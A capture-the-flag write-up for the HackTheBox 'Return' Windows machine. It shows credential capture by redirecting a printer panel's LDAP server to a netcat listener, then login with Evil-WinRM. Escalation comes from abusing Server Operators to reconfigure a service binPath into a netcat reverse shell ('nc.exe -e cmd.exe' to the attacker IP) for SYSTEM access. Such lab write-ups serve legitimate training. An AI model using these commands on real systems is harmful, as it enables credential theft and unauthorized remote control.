# Return

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/return](https://imagitech.online/writeups/hackthebox/return)

[Machine link](https://app.hackthebox.com/machines/Return)

---

## Target

10.129.95.241

## Nmap

```bash
nmap -sC -A 10.129.95.241
```

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: HTB Printer Admin Panel
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
Service Info: Host: PRINTER; OS: Windows
```

## Open Ports Summary

```text
445      SMB
389      LDAP
```

---

## Task 1

Running an Nmap scan reveals port 445 open on the remote machine. What is the service that is commonly found on this port?

**Answer:** `smb`

---

## Task 2

Which port is typically used by the LDAP service?

**Answer:** `389`

---

## Task 3

What is the username leaked by a page on the website on TCP 80?

![HTB Printer Admin Panel](../../../screenshots/return-printer-home.png)

**Answer:** `svc-printer`

---

## Task 4

In the settings page mentioned previously, which field can we alter in order to potentially instruct the printer to connect back to our own machine?

![Printer settings showing the Server Address field](../../../screenshots/return-settings.png)

**Answer:** `Server Address`

---

## Task 5

After we instruct the printer to connect back to our own machine on the default LDAP port, what is the password that the printer attempts to authenticate with?

Change the server address to our own IP and save the settings:

![Server Address changed to the attacker's IP](../../../screenshots/return-server-address-changed.png)

Start a listener on port 389 and wait for the printer to authenticate. It sends the username and password in clear text:

```bash
sudo nc -lvnp 389
```

```text
Connection received on 10.129.95.241
0* %return\svc-printer 1edF…12!!
```

![Netcat capture of the LDAP bind credentials](../../../screenshots/return-ldap-capture.png)

**Answer:** `1edF…12!!`

---

## User Flag

Use crackmapexec to enumerate the SMB shares, then connect with Evil-WinRM:

```bash
crackmapexec smb 10.129.95.241 -u svc-printer -p '1edF…12!!' --shares
evil-winrm -i 10.129.95.241 -u svc-printer -p '1edF…12!!'
```

![Crackmapexec authenticating and listing shares](../../../screenshots/return-crackmapexec.png)

```text
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> type user.txt
c3d9…c124
```

---

## Task 7

After connecting to the system and running the `whoami /groups` command, you will notice that the user is a member of quite a few groups. One of these groups can potentially be used to escalate our privileges. What is the name of this group?

**Answer:** `Server Operators`

---

## Root Flag

Start a listener on our machine, then download the Windows netcat binary and upload it to the target:

```bash
nc -lvnp 4444
wget https://github.com/rahuldottech/netcat-for-windows/releases/download/1.12/nc64.exe
python3 -m http.server
```

```text
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> wget http://10.10.14.173:8000/nc64.exe -outfile nc.exe
```

Server Operators can change service configuration, so point the VMTools service at our netcat binary and start it:

```text
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> sc.exe config VMTools binPath="C:\Users\svc-printer\desktop\nc.exe -e cmd.exe 10.10.14.173 4444"
[SC] ChangeServiceConfig SUCCESS
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> sc.exe start VMTools
```

The listener receives a shell as SYSTEM:

```text
Connection received on 10.129.95.241 63142
Microsoft Windows [Version 10.0.17763.107]
C:\Windows\system32>
```

Navigate to the Administrator desktop and read the flag:

```text
C:\Users\Administrator\Desktop>type root.txt
b0de…e347
```

The server kept getting stuck partway through changing directories, so I had to rerun `sc.exe start VMTools` a few times before I could read the flag.

![You have solved Return](../../../screenshots/return-solved.png)
